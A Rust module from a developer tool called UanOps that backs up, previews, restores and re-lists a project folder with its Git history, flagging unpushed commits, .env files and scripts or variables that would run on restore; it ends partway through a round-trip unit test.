//! A backup of one project: its files with all of Git, and what UanOps knows about it. Restoring makes a new folder and
//! treats what was in the backup like any folder nobody has looked at yet.
use crate::add::{self, New, overlap};
use crate::events::{Area, How, note};
use crate::host::files::{self, Files, ask};
use crate::host::pack::{Made, Pack, Unpacked, Weight};
use crate::host::{Cancel, Host, Run};
use crate::hosts::Hosts;
use crate::packages::now_ms;
use crate::patch::{Patch, Stage};
use crate::project::must;
use crate::registry::{HostId, Project, Registry};
use crate::store::{Lock, Store};
use crate::{tidy, trust, wake, when};
use serde::de::DeserializeOwned;
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::time::Duration;

/// Goes up when an older UanOps could not restore it properly.
const FORMAT: u32 = 1;
const SHORT: Duration = Duration::from_secs(30);

/// What a backup says about itself.
#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct About {
    pub format: u32,
    pub made_ms: u64,
    /// The UanOps that made it.
    pub uanops: String,
    /// The system it was on: `windows`, `linux` or `macos`.
    pub system: String,
    /// Where the project is in the folder that was saved. Empty when it is that folder.
    #[serde(default)]
    pub inside: String,
    pub files: u64,
    pub bytes: u64,
    /// Whether files such as `.env.local`, and variables set in UanOps, are in it.
    pub env: bool,
    /// Whether the project had any of those. Backups made up to 0.1.35 do not say.
    #[serde(default)]
    pub any_env: Option<bool>,
    /// Folders that can be made again and are not in it.
    pub left_out: Vec<String>,
    /// Programs it was used with, such as `node v24.1.0`.
    pub programs: Vec<String>,
    pub project: Project,
    #[serde(default)]
    pub updates: Vec<Patch>,
}

/// What a backup would be, before it is made.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Look {
    /// Set, and nothing else, when the project is a folder in this larger repository, which has its commits: only all of it
    /// can be backed up.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub around: Option<String>,
    /// The folder that would be saved, and where the project is in it.
    pub folder: String,
    pub inside: String,
    pub files: u64,
    pub bytes: u64,
    pub env: Vec<String>,
    /// Names of the variables set in UanOps, which are saved with those files.
    pub vars: Vec<String>,
    pub left_out: Vec<String>,
    pub left_kb: u64,
    /// What is nowhere else, such as `3 commits not pushed`.
    pub only_here: Vec<String>,
    /// How many commits could be pushed: there is a remote that does not have them.
    pub to_push: usize,
    /// What it cannot hold, or what to know about where it goes.
    pub warnings: Vec<String>,
    /// What would be lost if the folder went. It cannot be archived.
    pub blocks: Vec<String>,
    /// Links that lead out of the project. What they lead to stays, and is not in the file.
    pub outside: Vec<String>,
    /// Only when it is to be archived: whether its site is online.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub site: Option<crate::online::Look>,
}

#[derive(Clone, Debug, Default)]
pub struct Wish {
    pub env: bool,
    /// The whole repository, when the project is a folder in a larger one.
    pub whole: bool,
    /// A `.zip` instead of a `.tar.gz`.
    pub zip: bool,
}

pub(crate) fn pack<T: DeserializeOwned>(host: &dyn Host, what: &Pack, cancel: &Cancel) -> Result<T, String> {
    serde_json::from_value(host.pack(what, cancel)?).map_err(|e| e.to_string())
}
fn git(host: &dyn Host, at: &str, argv: &[&str]) -> Result<String, String> {
    must(host, at, &["git", "--no-optional-locks"].iter().chain(argv).copied().collect::<Vec<_>>(), SHORT)
}
fn count(n: usize, one: &str, many: &str) -> Option<String> {
    match n { 0 => None, 1 => Some(format!("1 {one}")), n => Some(format!("{n} {many}")) }
}

/// The folder to save, where the project is in it, and whether that is a repository.
pub(crate) fn root(host: &dyn Host, p: &Project, whole: bool) -> Result<(String, String, bool), String> {
    if !host.is_dir(&p.path)? {
        return Err(format!("there is no folder {}", p.path));
    }
    let names: Vec<String> = ask(host, &Files::Names { path: p.path.clone() })?;
    if names.iter().any(|n| n == ".git") {
        // With a link or a file there, the commits are in another folder, and a backup without them would look complete.
        let own: Vec<String> = ask(host, &Files::Own { folder: p.path.clone(), paths: vec![".git/HEAD".into()] })?;
        if own.is_empty() || !host.is_dir(&format!("{}/.git", p.path))? {
            return Err("its commits are kept in another folder, because it is a worktree or a submodule. Back up the main folder instead".into());
        }
        lent(host, &p.path)?;
        return Ok((p.path.clone(), String::new(), true));
    }
    let inside = match git(host, &p.path, &["rev-parse", "--show-prefix"]) {
        Ok(t) => t.trim_end_matches(['\n', '\r']).trim_end_matches('/').to_string(),
        // Without an answer from Git, a folder above it can still say that its commits are there.
        Err(e) => match above(host, &p.path)? {
            Some(top) => return Err(format!("it is in the repository in {top}, and Git does not answer: {e}")),
            None => String::new(),
        },
    };
    // A folder that a repository around it knows nothing of stands on its own, such as one in a home folder kept in Git.
    if inside.is_empty() || git(host, &p.path, &["ls-files", "--", "."])?.trim().is_empty() {
        return Ok((p.path.clone(), String::new(), false));
    }
    let plain = p.path.replace('\\', "/");
    let top = plain.trim_end_matches('/').strip_suffix(&inside).filter(|t| t.ends_with('/')).map(|t| p.path[..t.len() - 1].to_string()).ok_or("the repository around it could not be found")?;
    if !whole {
        return Err(format!("it is part of the repository in {top}, where its commits are. Back up the whole repository instead"));
    }
    if !host.is_dir(&format!("{top}/.git"))? {
        return Err("its commits are kept in another folder, because it is a worktree or a submodule. Back up the main folder instead".into());
    }
    lent(host, &top)?;
    Ok((top, inside, true))
}
/// The nearest folder above that has a `.git`.
fn above(host: &dyn Host, path: &str) -> Result<Option<String>, String> {
    let mut at = path.trim_end_matches(['/', '\\']);
    while let Some(n) = at.rfind(['/', '\\']) {
        at = &at[..n];
        // Of a whole disk, only the slash makes it a folder.
        let dir = if at.is_empty() || at.ends_with(':') { &path[..n + 1] } else { at };
        // One that this person cannot look into is not theirs.
        if ask::<Vec<String>>(host, &Files::Names { path: dir.into() }).is_ok_and(|all| all.iter().any(|n| n == ".git")) {
            return Ok(Some(dir.into()));
        }
    }
    Ok(None)
}
/// `git clone --shared` leaves commits in the folder it was made from.
fn lent(host: &dyn Host, top: &str) -> Result<(), String> {
    match host.read_file(&format!("{top}/.git/objects/info/alternates")) {
        Ok(t) if !t.trim().is_empty() => Err("some of its commits are kept in another repository. `git repack -a -d` brings them here, then try again".into()),
        _ => Ok(()),
    }
}

/// What Git, or nobody, has besides this folder. Err when Git does not answer: saying nothing would sound safe.
fn only_here(host: &dyn Host, top: &str, repo: bool, env: usize) -> Result<(Vec<String>, usize), String> {
    let (mut out, mut to_push) = (Vec::new(), 0);
    if !repo {
        out.push("everything, because it is not in Git".into());
        return Ok((out, 0));
    }
    if git(host, top, &["remote"])?.trim().is_empty() {
        out.push("all commits, because the repository has no remote".into());
    } else {
        // Commits made without a branch are only there. A new repository has no HEAD yet.
        let head: &[&str] = if git(host, top, &["rev-parse", "--verify", "--quiet", "HEAD"]).is_ok() { &["HEAD"] } else { &[] };
        to_push = git(host, top, &["rev-list", "--count", "--branches"].iter().chain(head).chain(&["--not", "--remotes"]).copied().collect::<Vec<_>>())?.trim().parse().map_err(|_| "Git did not say what is not pushed")?;
        out.extend(count(to_push, "commit not pushed", "commits not pushed"));
    }
    out.extend(count(git(host, top, &["stash", "list", "--format=%H"])?.lines().count(), "stash", "stashes"));
    out.extend(count(git(host, top, &["status", "--porcelain", "--untracked-files=normal", "--ignore-submodules=none"])?.lines().count(), "file not committed", "files not committed"));
    out.extend(count(env, "file with variables, such as .env", "files with variables, such as .env"));
    Ok((out, to_push))
}

pub(crate) fn find(r: &Registry, id: &str) -> Result<Project, String> {
    r.get(id).cloned().ok_or(format!("no project `{id}`"))
}

/// Changes nothing. `to` is the folder it would go into, if there is one yet.
pub fn look(hosts: &Hosts, store: &dyn Store, id: &str, wish: &Wish, to: Option<&str>, cancel: &Cancel) -> Result<Look, String> {
    let p = find(&store.load_registry()?, id)?;
    let host = hosts.get(&p.host)?;
    if !wish.whole {
        let (top, inside, _) = root(host.as_ref(), &p, true)?;
        if !inside.is_empty() {
            return Ok(Look { around: Some(top), ..Look::default() });
        }
    }
    seen(host.as_ref(), &p, wish, to, cancel)
}
pub(crate) fn seen(host: &dyn Host, p: &Project, wish: &Wish, to: Option<&str>, cancel: &Cancel) -> Result<Look, String> {
    let (folder, inside, repo) = root(host, p, wish.whole)?;
    let (left_out, left_kb) = tidy::spare(host, &Project { path: folder.clone(), ..p.clone() }, repo)?;
    let w: Weight = pack(host, &Pack::Weigh { folder: folder.clone(), leave: left_out.clone() }, cancel)?;
    if let Some(l) = w.out.iter().find(|l| l.starts_with(".git/")) {
        return Err(format!("a part of its Git folder is somewhere else, and would be missing: {l}"));
    }
    let (only_here, to_push) = only_here(host, &folder, repo, w.env.len())?;
    let (mut warnings, mut blocks) = (Vec::new(), Vec::new());
    if !w.odd.is_empty() {
        blocks.push(format!("Not in it, because a file cannot hold them: {}", w.odd.join(", ")));
    }
    if !w.out.is_empty() {
        warnings.push(format!("Not in it, because these links lead out of the project: {}", few(&w.out)));
    }
    if !w.apart.is_empty() {
        blocks.push(format!("The commits of these repositories in it are in another folder, and not saved: {}", few(&w.apart)));
    }
    let trees = format!("{folder}/.git/worktrees");
    if repo && host.is_dir(&trees)? && !ask::<Vec<String>>(host, &Files::Names { path: trees })?.is_empty() {
        blocks.push("Other working folders of this repository, made with `git worktree`, are not in it, nor what is not committed there".into());
    }
    let names: Vec<String> = ask(host, &Files::Names { path: folder.clone() })?;
    if names.iter().any(|n| ["docker-compose.yml", "docker-compose.yaml", "compose.yml", "compose.yaml"].contains(&n.as_str())) {
        warnings.push("Databases and other data in Docker are not in it".into());
    }
    if let Some(cloud) = to.and_then(cloud) {
        if wish.env && !(w.env.is_empty() && p.env.is_empty()) {
            warnings.push(format!("{cloud} would upload it with the variables, which are often passwords"));
        }
        warnings.push(format!("{cloud} keeps folders the same everywhere: deleted on one computer, the backup is gone on all of them"));
    }
    if let Some(to) = to && in_distro(host, &p.host, to) {
        warnings.push("The backup would be inside WSL, and is gone when that WSL distro is removed".into());
    }
    if let Some(to) = to && same_disk(host, &p.host, &folder, to) {
        warnings.push("The backup would be on the same disk as the project, so it is lost with it when that disk fails. An external drive or a second copy elsewhere is safer".into());
    }
    warnings.splice(0..0, blocks.iter().cloned());
    // A backup has them, but deleting them here would delete them where they are.
    if !w.mounts.is_empty() {
        blocks.push(format!("These folders in it are really somewhere else, and would be emptied there. Unmount them first: {}", few(&w.mounts)));
    }
    Ok(Look { site: None, blocks, outside: w.out, around: None, folder, inside, files: w.files, bytes: w.bytes, env: w.env, vars: p.env.keys().cloned().collect(), left_out, left_kb, only_here, to_push, warnings })
}
fn few(all: &[String]) -> String {
    let more = if all.len() > 5 { format!(" and {} more", all.len() - 5) } else { String::new() };
    format!("{}{more}", all[..all.len().min(5)].join(", "))
}
/// Whether a folder is among the files of a WSL distro, and not on a disk of Windows.
fn in_distro(host: &dyn Host, id: &HostId, to: &str) -> bool {
    let wsl = matches!(id, HostId::Wsl(_)) || !host.windows() && std::env::var_os("WSL_DISTRO_NAME").is_some();
    wsl && place(host, id, to).is_ok_and(|to| !to.starts_with("/mnt/"))
}
/// False when that cannot be told.
fn same_disk(host: &dyn Host, id: &HostId, folder: &str, to: &str) -> bool {
    let Ok(to) = place(host, id, to) else { return false };
    if host.windows() {
        let disk = |p: &str| p.get(..2).filter(|d| d.ends_with(':')).map(str::to_lowercase);
        return disk(folder).is_some() && disk(folder) == disk(&to);
    }
    // The files of a distro are in one large file on disk C.
    if matches!(id, HostId::Wsl(_)) && (to == "/mnt/c" || to.starts_with("/mnt/c/")) && !folder.starts_with("/mnt/") {
        return true;
    }
    // The folder may not be there yet.
    let mut at = to.as_str();
    while !at.is_empty() && !host.is_dir(at).unwrap_or(false) {
        at = at.rfind('/').map_or("", |n| &at[..n]);
    }
    let at = if at.is_empty() { "/" } else { at };
    host.run(&Run::new(["df", "-P", folder, at]).timeout(SHORT), &Cancel::default()).ok().filter(|o| o.ok()).is_some_and(|o| {
        let disks: Vec<&str> = o.stdout.lines().skip(1).filter_map(|l| l.split_whitespace().next()).collect();
        disks.len() == 2 && disks[0] == disks[1]
    })
}
fn cloud(path: &str) -> Option<&'static str> {
    let path = path.to_lowercase().replace('\\', "/");
    [("/onedrive", "OneDrive"), ("/dropbox", "Dropbox"), ("/google drive", "Google Drive"), ("/googledrive", "Google Drive"), ("/my drive", "Google Drive"), ("/icloud", "iCloud"), ("/mobile documents", "iCloud"), ("/nextcloud", "Nextcloud")].into_iter().find(|(n, _)| path.contains(n)).map(|x| x.1)
}

/// A folder or file as the machine of the project names it. In WSL, one of Windows is under `/mnt`.
pub fn place(host: &dyn Host, id: &HostId, typed: &str) -> Result<String, String> {
    let typed = typed.trim().trim_matches('"').trim();
    let windows = typed.as_bytes().get(1) == Some(&b':') && typed.as_bytes()[0].is_ascii_alphabetic();
    if windows && !host.windows() {
        let out = host.run(&Run::new(["wslpath", "-u", typed]).timeout(SHORT), &Cancel::default()).map_err(|_| format!("{typed} is a folder of Windows, which cannot be reached from here"))?;
        return if out.ok() { Ok(out.stdout.trim_end_matches('\n').trim_end_matches('/').into()) } else { Err(format!("{typed} cannot be reached from WSL")) };
    }
    if !windows && let Some(rest) = typed.strip_prefix("~/") && !host.windows() {
        let home = host.run(&Run::new(["sh", "-c", "printf %s \"$HOME\""]).timeout(SHORT), &Cancel::default())?.stdout;
        return Ok(format!("{home}/{}", rest.trim_end_matches('/')));
    }
    let (at, path) = add::place(id, typed)?;
    if at != *id {
        return Err(format!("{typed} is on another machine than the project"));
    }
    Ok(path)
}

/// Makes it in this folder, and returns the path of the file, what it left out, and what it could not hold.
pub fn make(hosts: &Hosts, store: &dyn Store, id: &str, wish: &Wish, to: &str, cancel: &Cancel) -> Result<Saved, String> {
    let r = store.load_registry()?;
    let p = find(&r, id)?;
    let done = made(hosts, store, &r, &p, wish, to, cancel);
    match &done {
        Ok(s) => note(store, Area::Projects, Some(id), How::Done, &format!("Backed up, {}", tidy::size(s.made.bytes / 1024)), &s.file),
        Err(e) if e != "cancelled" => note(store, Area::Projects, Some(id), How::Failed, "Could not be backed up", e),
        Err(_) => {}
    }
    done
}
fn made(hosts: &Hosts, store: &dyn Store, r: &Registry, p: &Project, wish: &Wish, to: &str, cancel: &Cancel) -> Result<Saved, String> {
    let host = hosts.get(&p.host)?;
    let host = host.as_ref();
    let (folder, _, _) = root(host, p, wish.whole)?;
    let _locks = hold(store, r, &p.host, &folder)?;
    save(host, store, p, wish, to, cancel)
}
/// Nothing is updated or started meanwhile, also not by a project in the same folder.
pub(crate) fn hold(store: &dyn Store, r: &Registry, at: &HostId, folder: &str) -> Result<Vec<Lock>, String> {
    let mut locks = Vec::new();
    for o in r.projects.iter().filter(|o| o.host == *at && overlap(at, &o.path, folder)) {
        locks.push(store.lock_patches(&o.id)?.ok_or(format!("the packages of {} are being changed right now", o.name))?);
        if store.load_patches(&o.id)?.first().is_some_and(|l| matches!(l.stage, Stage::Begun | Stage::Applied | Stage::Interrupted)) {
            return Err(format!("an update of {} waits to be finished. Commit it or undo it first", o.name));
        }
    }
    Ok(locks)
}
/// The caller holds the locks.
pub(crate) fn save(host: &dyn Host, store: &dyn Store, p: &Project, wish: &Wish, to: &str, cancel: &Cancel) -> Result<Saved, String> {
    let dir = place(host, &p.host, to)?;
    let l = seen(host, p, wish, None, cancel)?;
    let mut leave = l.left_out.clone();
    let mut project = p.clone();
    if !wish.env {
        leave.extend(l.env.iter().cloned());
        project.env.clear();
    }
    let manager = crate::add::manager(host, &p.path, &host.read_file(&format!("{}/package.json", p.path)).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default());
    // Yarn runs a file of the project, whatever it is asked.
    let programs = ["node", manager.as_str()].iter().filter(|m| crate::managers::may_ask(host, &p.path, m).is_ok()).filter_map(|m| must(host, &p.path, &[m, "--version"], SHORT).ok().map(|v| format!("{m} {}", v.trim()))).collect();
    let now = now_ms();
    let about = About {
        format: FORMAT, made_ms: now, uanops: crate::VERSION.into(), system: if host.windows() { "windows" } else if cfg!(target_os = "macos") { "macos" } else { "linux" }.into(),
        inside: l.inside, files: l.files - if wish.env { 0 } else { l.env.len() as u64 }, bytes: l.bytes, env: wish.env, any_env: Some(!l.env.is_empty() || !l.vars.is_empty()), left_out: l.left_out, programs, project, updates: store.load_patches(&p.id)?,
    };
    let (left_out, warnings) = (about.left_out.clone(), l.warnings);
    let texts = vec![("README.txt".to_string(), readme(&about)), ("about.json".into(), serde_json::to_string_pretty(&about).map_err(|e| e.to_string())?)];
    let stamp = stamp(now, wake::offset_ms());
    let slash = if host.windows() { '\\' } else { '/' };
    let file = format!("{}{slash}{}-{stamp}.{}", dir.trim_end_matches(['/', '\\']), p.id, if wish.zip { "zip" } else { "tar.gz" });
    let made = pack(host, &Pack::Make { folder: l.folder, leave, about: texts, to: file.clone() }, cancel)?;
    Ok(Saved { file, made, made_ms: now, left_out, warnings })
}
#[derive(Clone, Debug)]
pub struct Saved {
    pub file: String,
    pub made: Made,
    pub made_ms: u64,
    pub left_out: Vec<String>,
    pub warnings: Vec<String>,
}
/// `2026-12-28-231405`, as the clock on the wall says.
fn stamp(ms: u64, offset_ms: i64) -> String {
    let (y, m, d) = when::civil(when::day(ms, offset_ms));
    let s = ms.saturating_add_signed(offset_ms) / 1000 % 86_400;
    format!("{y}-{m:02}-{d:02}-{:02}{:02}{:02}", s / 3600, s / 60 % 60, s % 60)
}
fn readme(a: &About) -> String {
    let left = if a.left_out.is_empty() { "Nothing was left out.".into() } else { format!("Left out, because they can be made again:\n{}", a.left_out.iter().map(|f| format!("  {f}\n")).collect::<String>()) };
    format!("A backup of {}, made by UanOps {}.\n\nThe folder `project` holds its files as they were, with all of Git.\n`uanops-backup` holds what UanOps knows about it, and the checksum of every file.\n\n{}\n\n{left}\nTo restore it, use `uanops projects restore <this file> <new folder>`, or unpack it with any\nprogram that opens such files. Install its packages again before you start it.\n",
        a.project.name, a.uanops, if a.any_env == Some(false) { "The project had no files such as .env." } else if a.env { "Files such as .env are in it, and often hold passwords. Keep this backup where only you can read it." } else { "Files such as .env that were in the project are not in it." })
}

/// Removes what this backup left out, and returns how much that freed. For when the project is put aside for a while.
/// What it did not leave out stays, even if it could be made again.
pub fn free(hosts: &Hosts, store: &dyn Store, id: &str, left_out: &[String], cancel: &Cancel) -> Result<u64, String> {
    let mut kb = 0;
    for t in tidy::of(hosts, id, store)?.into_iter().filter(|t| t.folders.iter().all(|f| left_out.contains(f))) {
        let done = if cancel.is_set() { Err("stopped".into()) } else { tidy::remove(hosts, store, &t, cancel) };
        kb += done.map_err(|e| if kb == 0 { e } else { format!("{e}. Before that, {} was freed", tidy::size(kb)) })?;
    }
    Ok(kb)
}

/// What a file says it is a backup of. Does not check the rest of it.
pub fn read(host: &dyn Host, file: &str) -> Result<About, String> {
    let text: String = pack(host, &Pack::Read { file: file.into(), name: "about.json".into() }, &Cancel::default())?;
    let format = serde_json::from_str::<serde_json::Value>(&text).ok().and_then(|v| v["format"].as_u64()).ok_or("this is not a backup of UanOps, or it is damaged")?;
    if format > FORMAT as u64 {
        return Err("a newer UanOps made this backup. Update UanOps first".into());
    }
    serde_json::from_str(&text).map_err(|e| format!("this is not a backup of UanOps, or it is damaged: {e}"))
}
pub fn check(host: &dyn Host, file: &str, cancel: &Cancel) -> Result<Made, String> {
    pack(host, &Pack::Check { file: file.into() }, cancel)
}

/// Unpacked, but not in the list yet.
#[derive(Clone, Debug)]
pub struct Unlisted {
    pub host: HostId,
    pub folder: String,
    pub about: About,
    /// Links that were left out.
    pub links: Vec<String>,
    /// What in it starts programs as soon as Git or UanOps works with it. The person has to say that they trust it.
    pub starts: Vec<String>,
}
impl Unlisted {
    pub fn path(&self) -> String {
        let inside = &self.about.inside;
        if inside.is_empty() {
            self.folder.clone()
        } else if self.folder.starts_with('/') {
            format!("{}/{inside}", self.folder)
        } else {
            format!("{}\\{}", self.folder, inside.replace('/', "\\"))
        }
    }
}

/// Brings the files back into a new folder. Nothing of them is run.
pub fn unpack(hosts: &Hosts, store: &dyn Store, at: &HostId, file: &str, to: &str, cancel: &Cancel) -> Result<Unlisted, String> {
    let host = hosts.get(at)?;
    let host = host.as_ref();
    let (file, folder) = (place(host, at, file)?, place(host, at, to)?);
    if let Some(p) = store.load_registry()?.projects.iter().find(|p| p.host == *at && overlap(at, &p.path, &folder)) {
        return Err(format!("{folder} is where {} is, or was. Choose another folder, or remove that project from the list first", p.name));
    }
    let about = read(host, &file)?;
    if about.inside.split('/').any(|p| p == ".." || p == ".") || about.inside.contains(['\\', ':']) || about.inside.starts_with('/') {
        return Err("this is not a backup of UanOps, or it is damaged".into());
    }
    let there = host.is_dir(&folder)?;
    let done: Unpacked = pack(host, &Pack::Unpack { file, to: folder.clone() }, cancel)?;
    let mut out = Unlisted { host: at.clone(), folder, about, links: done.links, starts: Vec::new() };
    let found = starts(host, &out, &done.repos).and_then(|s| if host.is_dir(&out.path())? { Ok(s) } else { Err("the project's folder is not in it".into()) });
    match found {
        Ok(s) => out.starts = s,
        Err(e) => {
            let _ = discard_on(host, &out.folder, there);
            return Err(e);
        }
    }
    Ok(out)
}
fn starts(host: &dyn Host, u: &Unlisted, repos: &[String]) -> Result<Vec<String>, String> {
    // Each is looked at with a few calls of Git.
    const MOST: usize = 100;
    let mut out = Vec::new();
    for r in repos.iter().take(MOST) {
        let at = if r.is_empty() { u.folder.clone() } else if u.folder.starts_with('/') { format!("{}/{r}", u.folder) } else { format!("{}\\{}", u.folder, r.replace('/', "\\")) };
        match trust::brought(host, &at) {
            Ok(all) if r.is_empty() => out.extend(all),
            Ok(all) => out.extend(all.into_iter().map(|x| format!("in {r}: {x}"))),
            Err(e) if r.is_empty() => return Err(e),
            Err(_) => out.push(format!("the Git repository in {r}, which could not be looked at")),
        }
    }
    if repos.len() > MOST {
        out.push(format!("{} more Git repositories in it, which were not looked at", repos.len() - MOST));
    }
    if crate::managers::unexplained(host, &u.path()) {
        out.push("installed packages, which UanOps would take for packages you installed here".into());
    }
    let p = &u.about.project;
    // What the project's own package.json says, or one step of it, is what `npm run` would do as well.
    let slash = if host.windows() { '\\' } else { '/' };
    let own: serde_json::Value = host.read_file(&format!("{}{slash}package.json", u.path())).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
    let its = |c: &str| own["scripts"].as_object().is_some_and(|s| s.values().any(|v| v.as_str().is_some_and(|v| v.trim() == c.trim() || v.split("&&").any(|step| step.trim() == c.trim()))));
    out.extend(p.scripts.iter().filter(|(_, c)| !usual(c) && !its(c)).map(|(name, c)| format!("the command for {name}: {c}")));
    out.extend(p.env.iter().filter(|(k, _)| steers(k)).map(|(k, v)| format!("the variable {k} = {v}")));
    // One line each, and nothing that could hide another in a terminal.
    Ok(out.into_iter().map(|l| {
        let l: String = l.chars().flat_map(|c| if c.is_control() || ('\u{202a}'..='\u{202e}').contains(&c) || ('\u{2066}'..='\u{2069}').contains(&c) { c.escape_default().collect() } else { vec![c] }).collect();
        if l.chars().count() > 300 { format!("{}…", l.chars().take(300).collect::<String>()) } else { l }
    }).collect())
}
/// `npm run dev`, which runs what the project's own package.json says.
fn usual(command: &str) -> bool {
    let words: Vec<&str> = command.split_whitespace().collect();
    let plain = |w: &str| w.starts_with(|c: char| c.is_ascii_alphanumeric()) && w.chars().all(|c| c.is_ascii_alphanumeric() || "-_:.".contains(c));
    match words[..] {
        [] => true,
        [m, name] | [m, "run", name] => ["npm", "pnpm", "yarn", "bun"].contains(&m) && plain(name),
        _ => false,
    }
}
/// Variables that decide which programs or files are run.
fn steers(name: &str) -> bool {
    let n = name.to_ascii_uppercase();
    ["PATH", "PATHEXT", "COMSPEC", "SHELL", "HOME", "USERPROFILE", "BASH_ENV", "ENV", "NODE_OPTIONS", "NODE_PATH", "BROWSER", "EDITOR", "VISUAL", "PAGER"].contains(&n.as_str())
        || ["NPM_", "PNPM_", "YARN_", "BUN_", "COREPACK_", "GIT_", "LD_", "DYLD_"].iter().any(|p| n.starts_with(p))
}
/// Removes what [`unpack`] made, when the person does not trust it.
pub fn discard(hosts: &Hosts, u: &Unlisted) -> Result<(), String> {
    discard_on(hosts.get(&u.host)?.as_ref(), &u.folder, false)
}
fn discard_on(host: &dyn Host, folder: &str, there: bool) -> Result<(), String> {
    files::remove(host, folder)?;
    if there { ask(host, &Files::CreateFolder { path: folder.into() }) } else { Ok(()) }
}

/// Puts it in the list and returns its id and port. It gets its old port, unless another project has that now.
pub fn list(store: &dyn Store, u: &Unlisted) -> Result<(String, u16), String> {
    let (old, settings) = (&u.about.project, store.load_settings()?);
    let (mut id, mut port) = (String::new(), 0);
    store.change_registry(&mut |r| {
        port = if old.port >= 1024 && r.projects.iter().all(|p| p.port != old.port) { old.port } else { add::free_port(r, &settings.ports) };
        id = add::insert(r, &New { host: u.host.clone(), path: u.path(), name: old.name.clone(), description: old.description.clone(), category: if old.category.trim().is_empty() { "Projects".into() } else { old.category.clone() }, port: port.to_string(), dev: String::new(), build: String::new() })?;
        let p = r.projects.iter_mut().find(|p| p.id == id).ok_or("it could not be added")?;
        // What it does by itself, and which packages may run scripts, is for the person to say again: the file may be
        // someone else's.
        (p.scripts, p.holds, p.env, p.github) = (old.scripts.clone(), old.holds.clone(), old.env.clone(), old.github.clone());
        (p.health_url, p.not_on_vercel, p.restart_on_crash) = (old.health_url.clone().filter(|u| u.starts_with("http://") || u.starts_with("https://")), old.not_on_vercel, old.restart_on_crash);
        p.gates = old.gates.union(&settings.new_gates).cloned().collect();
        Ok(())
    })?;
    // Unfinished ones would offer an undo that belongs to another folder.
    let updates: Vec<Patch> = u.about.updates.iter().filter(|x| matches!(x.stage, Stage::Committed | Stage::Undone | Stage::Replaced)).cloned().collect();
    // Also when there are none: a project that was removed can have had this id, and left its own.
    store.save_patches(&id, &updates)?;
    note(store, Area::Projects, Some(&id), How::Done, &format!("Restored {}", old.name), &u.path());
    // It is among the projects again. The file stays where it is. If this fails, there is only a line too many.
    let _ = store.change_archives(&mut |all| { all.retain(|a| a.id != old.id || a.made_ms != u.about.made_ms || a.going.is_some()); Ok(()) });
    Ok((id, port))
}

/// For scripts.
pub fn as_json(u: &Unlisted) -> serde_json::Value {
    json!({ "host": u.host, "path": u.path(), "links_left_out": u.links, "starts": u.starts, "made_ms": u.about.made_ms })
}

#[cfg(all(test, unix))]
pub(crate) mod tests {
    use super::*;
    use crate::host::LocalHost;
    use crate::store::JsonStore;
    use std::path::PathBuf;

    pub(crate) struct Bench { pub dir: PathBuf, pub store: JsonStore, pub hosts: Hosts }
    impl Bench {
        pub fn new(name: &str) -> Self {
            let dir = std::env::temp_dir().join(format!("uanops-backup-{name}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(&dir).unwrap();
            Self { store: JsonStore::new(dir.join("data")), hosts: Hosts::new(None), dir }
        }
        pub fn at(&self, p: &str) -> String { self.dir.join(p).display().to_string() }
        pub fn put(&self, p: &str, text: &str) {
            let p = self.dir.join(p);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, text).unwrap();
        }
        pub fn git(&self, at: &str, argv: &[&str]) -> String {
            let all = [&["git", "-c", "user.name=Me", "-c", "user.email=me@example.com"], argv].concat();
            let o = LocalHost::new().run(&Run::new(all).cwd(self.at(at)), &Cancel::default()).unwrap();
            assert!(o.ok(), "{argv:?} {}", o.stderr);
            o.stdout
        }
        pub fn add(&self, name: &str, path: &str, port: u16) -> String {
            add::add(&self.store, &New { path: self.at(path), name: name.into(), category: "Sites".into(), port: port.to_string(), dev: "npm run dev".into(), ..New::default() }).unwrap()
        }
    }
    impl Drop for Bench {
        fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.dir); }
    }
    fn all() -> Wish { Wish { env: true, ..Wish::default() } }

    #[test]
    fn everything_git_does_not_have_comes_back() {
        let b = Bench::new("round");
        let c = Cancel::default();
        for (p, t) in [("shop/package.json", "{}"), ("shop/package-lock.json", "{}"), ("shop/.gitignore", "node_modules\n.env*\n.next\n")] { b.put(p, t); }
        b.git("shop", &["init", "-q", "-b", "main"]);
        b.git("shop", &["add", "."]);
        b.git("shop", &["commit", "-qm", "one"]);
        b.put("shop/package.json", "{\"stashed\":1}");
        b.git("shop", &["stash", "-q"]);
        b.put("shop/new.ts", "not committed");
        b.put("shop/.env.local", "KEY=secret");
        b.put("shop/node_modules/x/big.js", &"x".repeat(2 << 20));
        b.put("shop/.next/cache/big", &"x".repeat(2 << 20));
        let id = b.add("Shop", "shop", 4100);
        b.store.change_registry(&mut |r| { let p = r.projects.iter_mut().find(|p| p.id == id).unwrap(); p.env.insert("TOKEN".into(), "secret".into()); p.holds.insert("left-pad".into()); p.autostart = true; Ok(()) }).unwrap();

        let l = look(&b.hosts, &b.store, &id, &all(), Some("/home/me/OneDrive/x"), &c).unwrap();
        assert_eq!(l.left_out, [".next", "node_modules"]);
        assert_eq!(l.only_here, ["all commits, because the repository has no remote", "1 stash", "1 file not committed", "1 file with variables, such as .env"]);
        // Nowhere to push to, so there is nothing to suggest.
        assert_eq!(l.to_push, 0);
        assert!(l.warnings.iter().any(|w| w.starts_with("OneDrive")) && l.left_kb >= 4096, "{l:?}");

        let Saved { file, .. } = make(&b.hosts, &b.store, &id, &all(), &b.at("safe"), &c).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("again"), &c).unwrap();
        assert!(u.starts.is_empty() && u.links.is_empty() && u.about.any_env == Some(true), "{u:?}");
        // One made before that was said can still be read.
        let mut old = json!(u.about);
        old.as_object_mut().unwrap().remove("any_env");
        assert_eq!(serde_json::from_value::<About>(old).unwrap().any_env, None);
        let (new, port) = list(&b.store, &u).unwrap();
        assert_ne!((new.as_str(), port), (id.as_str(), 4100));
        assert_eq!(std::fs::read_to_string(b.dir.join("again/.env.local")).unwrap(), "KEY=secret");
        assert!(!b.dir.join("again/node_modules").exists() && !b.dir.join("again/.next").exists());
